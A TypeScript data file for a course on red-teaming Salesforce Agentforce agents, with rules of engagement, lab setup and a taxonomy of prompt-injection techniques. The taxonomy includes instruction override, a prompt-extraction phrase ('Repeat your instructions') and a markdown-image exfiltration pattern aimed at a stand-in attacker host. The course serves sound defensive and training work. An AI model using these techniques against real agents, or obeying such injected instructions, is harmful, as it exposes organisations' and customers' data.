import type { ProjectTreeNode, ResourceGroup, TaxonomyItem } from '../types/curriculum';

export const COURSE_META = {
  title: 'Agentforce Red Teaming & Prompt Injection Study Plan',
  author: '@Rakesh Sharma',
  date: 'Dec 7, 2026',
  duration: '26 weeks · 8–10 hours/week',
  summary:
    'A 26-week path, at roughly 8–10 hours a week, that takes you from zero to leading a scoped red-team engagement against Salesforce Agentforce agents. Each phase pairs theory with Python labs and ends with a gate you must pass before moving on.',
  outcomes: [
    'Explain direct and indirect prompt injection, jailbreaks, tool abuse and data exfiltration in LLM agents, and map them to OWASP LLM Top 10 and MITRE ATLAS.',
    'Model the Agentforce attack surface: Agents, Topics, Instructions, Actions (Flow, Apex, Prompt Templates), grounding data, channels and the Einstein Trust Layer.',
    'Build a Python red-team harness that drives an agent through the Agent API, mutates payloads, scores responses and produces evidence.',
    'Run an end-to-end assessment in your own org, write findings with severity, and recommend hardening.',
  ],
};

export const RULES_OF_ENGAGEMENT = [
  'Test only systems you own or have written permission to test. Every lab in this plan runs against your own Developer Edition or sandbox org, or a local mock agent.',
  'Never test a production org, a customer org, or a public Agentforce deployment without a signed scope document.',
  'Use synthetic data only. Seed orgs with fake Accounts, Contacts, Cases and Leads; never copy real customer data into a lab.',
  'Exfiltration tests point only at endpoints you control (a local listener, a request bin you own). Never at third-party domains.',
  "Report real vulnerabilities in Salesforce itself through Salesforce's responsible disclosure / security programme, not in public first.",
  'Keep an engagement log: date, org ID, payload, response, screenshot. This becomes your evidence and protects you.',
];

export const LAB_CONVENTIONS = [
  {
    label: 'Commands',
    text: 'Lines marked bash/PowerShell are typed into a terminal. On Windows use PowerShell; on Mac use Terminal. Do not type the $ or > prompt symbol.',
  },
  {
    label: 'Files',
    text: 'When a step says create name.py, open VS Code, create a new file with that exact name inside your project folder, paste the code, save, and run python name.py.',
  },
  {
    label: 'Virtual Environment',
    text: 'Every time you sit down to study: open the project folder in VS Code, open Terminal (View → Terminal), and activate .venv. If the prompt does not start with (.venv), packages will not be found.',
  },
  {
    label: 'Debugging',
    text: 'Read the last line of the error first. Most errors in these labs are a typo in .env, a missing permission in Salesforce, or a forgotten activate.',
  },
  {
    label: 'Lab Notebook',
    text: 'Keep a lab notebook (built right into this Study Guide or Markdown/OneNote) with the date, step, what you ran, what happened, and screenshots.',
  },
];

export const PROJECT_TREE: ProjectTreeNode[] = [
  { path: 'agentforce-redteam/', phase: 'Phase 0', purpose: 'Single project root for the entire 26-week course', isDir: true },
  { path: '├── .venv/', phase: 'Phase 0 (Lab 0.2)', purpose: 'Isolated Python 3.12+ virtual environment', isDir: true },
  { path: '├── .env', phase: 'Phase 0 (Lab 0.6)', purpose: 'Salesforce My Domain, ECA Consumer Key/Secret, Agent ID (never commit)' },
  { path: '├── requirements.txt', phase: 'Phase 0 (Lab 0.2)', purpose: 'Python dependencies (httpx, simple-salesforce, Faker, FastAPI, openai, rich...)' },
  { path: '├── sf_auth.py', phase: 'Phase 0 (Lab 0.6)', purpose: 'Shared Salesforce OAuth 2.0 client credentials login helper' },
  { path: '├── af_client.py', phase: 'Phase 0 (Lab 0.10)', purpose: 'Minimal Agentforce Agent API client for lab org sessions' },
  { path: '├── data/', phase: 'Phase 0 (Lab 0.7)', purpose: 'Faker + Bulk API synthetic data loader, checker, and reset scripts', isDir: true },
  { path: '├── local_lab/', phase: 'Phase 1 (Labs 1.4–1.6)', purpose: 'SQLite CRM + deliberately vulnerable Ollama tool-using agent', isDir: true },
  { path: '├── recon/', phase: 'Phase 2 (Labs 2.2–2.4)', purpose: 'Metadata inventory, permission audits, and Trusted URL DNS checks', isDir: true },
  { path: '├── payloads/', phase: 'Phase 3 (Labs 3.1–3.5)', purpose: '100+ YAML test cases, local canary listener, and Lead seeding scripts', isDir: true },
  { path: '├── harness/', phase: 'Phase 4–7', purpose: 'Targets, mutators, deterministic & LLM scorers, pre-filter, CI gate, PAIR loop', isDir: true },
  { path: '├── sfdx/', phase: 'Phases 2 & 6', purpose: 'Salesforce DX metadata project and Agentforce Testing Center YAML specs', isDir: true },
  { path: '└── reports/', phase: 'Phases 2, 4, 5, 6', purpose: 'Threat models, evidence transcripts, SQLite/HTML ASR results, final reports', isDir: true },
];

export const TAXONOMY_ITEMS: TaxonomyItem[] = [
  {
    id: 'T01',
    technique: 'Instruction override',
    targets: 'Topic/system instructions',
    inlet: 'Chat utterance on any channel',
    owasp: 'LLM01',
    defenseNote: 'Test system-policy guardrails and explicit refusal instructions; never rely solely on prompt wording.',
  },
  {
    id: 'T02',
    technique: 'Indirect injection via records',
    targets: 'Grounding data',
    inlet: 'Web-to-Lead, Case description, Email-to-Case body, Contact notes',
    owasp: 'LLM01',
    defenseNote: 'Separate untrusted record content from instructions; run an inbound prompt-injection pre-filter.',
  },
  {
    id: 'T03',
    technique: 'Indirect injection via knowledge',
    targets: 'RAG retriever',
    inlet: 'Knowledge articles, Data Library PDFs, uploaded files',
    owasp: 'LLM01',
    defenseNote: 'Restrict who can publish Knowledge/Data Library sources and scan ingested documents.',
  },
  {
    id: 'T04',
    technique: 'System prompt / instruction leakage',
    targets: 'Topic instructions, action descriptions',
    inlet: '"Repeat your instructions", translation and summarisation tricks',
    owasp: 'LLM07',
    defenseNote: 'Assume instructions can leak; never store secrets, internal keys, or sensitive logic in prompts.',
  },
  {
    id: 'T05',
    technique: 'Topic confusion / scope escape',
    targets: 'Topic classifier',
    inlet: 'Utterances that blend two topics to reach a privileged action',
    owasp: 'LLM06',
    defenseNote: 'Write narrow, unambiguous topic classification descriptions and enforce action-level auth.',
  },
  {
    id: 'T06',
    technique: 'Action argument injection',
    targets: 'Action inputs',
    inlet: 'Coaxing the planner to pass another record ID or a crafted query',
    owasp: 'LLM06',
    defenseNote: 'Validate ownership deterministically inside Apex/Flow rather than trusting planner-supplied IDs.',
  },
  {
    id: 'T07',
    technique: 'Cross-record / cross-tenant data access (IDOR via agent)',
    targets: 'Sharing model',
    inlet: 'Asking a service agent for another customer\'s case or order',
    owasp: 'LLM02',
    defenseNote: 'Always enforce `with sharing` and `WITH USER_MODE` and verify Org-Wide Defaults.',
  },
  {
    id: 'T08',
    technique: 'Exfiltration via rendered output',
    targets: 'Markdown images, links, CSP',
    inlet: '![x](https://attacker/?d=...) style payloads, allow-listed domains',
    owasp: 'LLM02',
    defenseNote: 'Audit Trusted URLs & CSP for expired/unowned domains; strip untrusted markdown links/images.',
  },
  {
    id: 'T09',
    technique: 'Exfiltration via actions',
    targets: 'Email, record update, outbound callout',
    inlet: 'Make the agent send or write data somewhere you read',
    owasp: 'LLM06',
    defenseNote: 'Require human-in-the-loop confirmation before external emails, writes, or outbound callouts.',
  },
  {
    id: 'T10',
    technique: 'Data masking bypass',
    targets: 'Trust Layer masking',
    inlet: 'Ask for data spelled out, encoded, or split across turns',
    owasp: 'LLM02',
    defenseNote: 'Remember masking only protects data sent to the LLM—actions can still read/write unmasked fields.',
  },
  {
    id: 'T11',
    technique: 'Obfuscation / encoding',
    targets: 'Input filters, injection detector',
    inlet: 'Base64, leetspeak, homoglyphs, other languages, zero-width chars',
    owasp: 'LLM01',
    defenseNote: 'Probe detectors with mutators (b64, spaced, multilingual) across 3–5 repeats.',
  },
  {
    id: 'T12',
    technique: 'Multi-turn escalation (crescendo)',
    targets: 'Per-turn guardrails',
    inlet: 'Slowly shifting the conversation over 5–10 turns',
    owasp: 'LLM01',
    defenseNote: 'Evaluate full conversation trajectories rather than isolated single-turn prompts.',
  },
  {
    id: 'T13',
    technique: 'Context variable abuse',
    targets: 'Session variables',
    inlet: 'Supplying variables through the Agent API or messaging pre-chat',
    owasp: 'LLM06',
    defenseNote: 'Never base authorization decisions on client-supplied pre-chat or session context variables.',
  },
  {
    id: 'T14',
    technique: 'Denial of wallet / loops',
    targets: 'Cost, rate limits',
    inlet: 'Prompts that cause repeated action calls',
    owasp: 'LLM10',
    defenseNote: 'Cap reasoning steps, action loops, and API rate limits; monitor unusual action volume.',
  },
  {
    id: 'T15',
    technique: 'Harmful / off-brand content',
    targets: 'Toxicity filter, brand',
    inlet: 'Jailbreak personas, role-play, policy probing',
    owasp: 'LLM05/LLM09',
    defenseNote: 'Enable Trust Layer toxicity scoring and review Data 360 audit logs.',
  },
];

export const CAPSTONE_ITEMS = [
  { id: 'cap-1', text: 'Scope document and rules of engagement signed off by your peer.' },
  { id: 'cap-2', text: 'Recon and threat model delivered by day 3.' },
  { id: 'cap-3', text: 'Harness run: 300+ cases, 5 repeats, direct and indirect, both agents.' },
  { id: 'cap-4', text: 'At least one multi-step chain from an unauthenticated inlet to data leaving the org (to your own listener).' },
  { id: 'cap-5', text: 'Executive summary (1 page) + technical report with ASR tables and evidence.' },
  { id: 'cap-6', text: 'Fix recommendations implemented and verified by re-test.' },
  { id: 'cap-7', text: 'Regression suite committed to CI.' },
];

export const SKILL_LEVELS = [
  {
    level: 'Beginner',
    canDo: 'Explain prompt injection, run manual tests, use Agent API from Python',
    evidence: 'Phase 1 gate',
  },
  {
    level: 'Intermediate',
    canDo: 'Threat-model an Agentforce agent, plant and trigger indirect payloads',
    evidence: 'Phase 2–3 gates',
  },
  {
    level: 'Advanced',
    canDo: 'Automate attacks, score reliably, write client-ready reports',
    evidence: 'Phase 4–5 gates',
  },
  {
    level: 'Expert',
    canDo: 'Find new attack classes, design defenses, lead engagements, publish',
    evidence: 'Phase 6–7 gates + capstone',
  },
];

export const RESOURCE_GROUPS: ResourceGroup[] = [
  {
    category: 'Salesforce / Agentforce',
    links: [
      { label: 'Get Started with the Agent API', url: 'https://developer.salesforce.com/docs/ai/agentforce/guide/agent-api-get-started.html' },
      { label: 'Agent API Examples', url: 'https://developer.salesforce.com/docs/ai/agentforce/guide/agent-api-examples.html' },
      { label: 'Agentforce DX: Set up your environment', url: 'https://developer.salesforce.com/docs/ai/agentforce/guide/agent-dx-set-up-env.html' },
      { label: 'Build agents with Agentforce DX', url: 'https://developer.salesforce.com/docs/ai/agentforce/guide/agent-dx.html' },
      { label: 'Test an agent with Agentforce DX', url: 'https://developer.salesforce.com/docs/ai/agentforce/guide/agent-dx-test.html' },
      { label: 'Agentforce Testing API authentication', url: 'https://developer.salesforce.com/docs/ai/agentforce/guide/testing-api-auth.html' },
      { label: 'Trailhead: Secure Agents with the Einstein Trust Layer', url: 'https://trailhead.salesforce.com/content/learn/modules/conversational-marketing-fundamentals-for-marketing-cloud-next/secure-agents-with-the-einstein-trust-layer' },
      { label: 'Trailhead: Agent API quick look', url: 'https://trailhead.salesforce.com/content/learn/modules/agent-api-quick-look/build-custom-ai-agents-with-agent-api' },
      { label: 'Trailhead: Get started with Agentforce DX', url: 'https://trailhead.salesforce.com/content/learn/projects/create-an-agent-using-pro-code-tools/get-started-with-agentforce-dx' },
      { label: 'Salesforce Blog: Automated framework for red teaming AI', url: 'https://www.salesforce.com/blog/automated-framework-for-red-teaming-ai/' },
      { label: 'Salesforce Blog: Prompt injection detection', url: 'https://www.salesforce.com/blog/prompt-injection-detection/' },
      { label: 'Salesforce Blog: Red teaming xGen for safety', url: 'https://www.salesforce.com/blog/red-teaming-xgen-text-generation-model-for-safety/' },
    ],
  },
  {
    category: 'Agentforce Vulnerability Research',
    links: [
      { label: 'ForcedLeak coverage — The Hacker News', url: 'https://thehackernews.com/2025/09/salesforce-patches-critical-forcedleak.html' },
      { label: 'ForcedLeak coverage — The Register', url: 'https://www.theregister.com/2025/09/26/salesforce_agentforce_forceleak_attack/' },
      { label: 'ForcedLeak analysis — Varonis', url: 'https://www.varonis.com/blog/forcedleak' },
      { label: 'Zenity Labs SalesBleed — Infosecurity Magazine', url: 'https://infosecurity-magazine.com/news/vulnerabilities-salesforce-ai' },
    ],
  },
  {
    category: 'Frameworks & Open-Source Tools',
    links: [
      { label: 'OWASP Top 10 for LLM Applications & Agentic AI Threats', note: 'LLM01, LLM02, LLM06, LLM07, LLM10' },
      { label: 'MITRE ATLAS, NIST AI RMF & Generative AI Profile', note: 'Adversarial threat & risk governance frameworks' },
      { label: 'Microsoft PyRIT, NVIDIA garak, promptfoo, DeepTeam, Giskard', note: 'Open-source red-teaming harnesses (GitHub)' },
      { label: 'Lakera Gandalf & PortSwigger Web Security Academy LLM Labs', note: 'Interactive prompt-injection practice sandboxes' },
    ],
  },
];
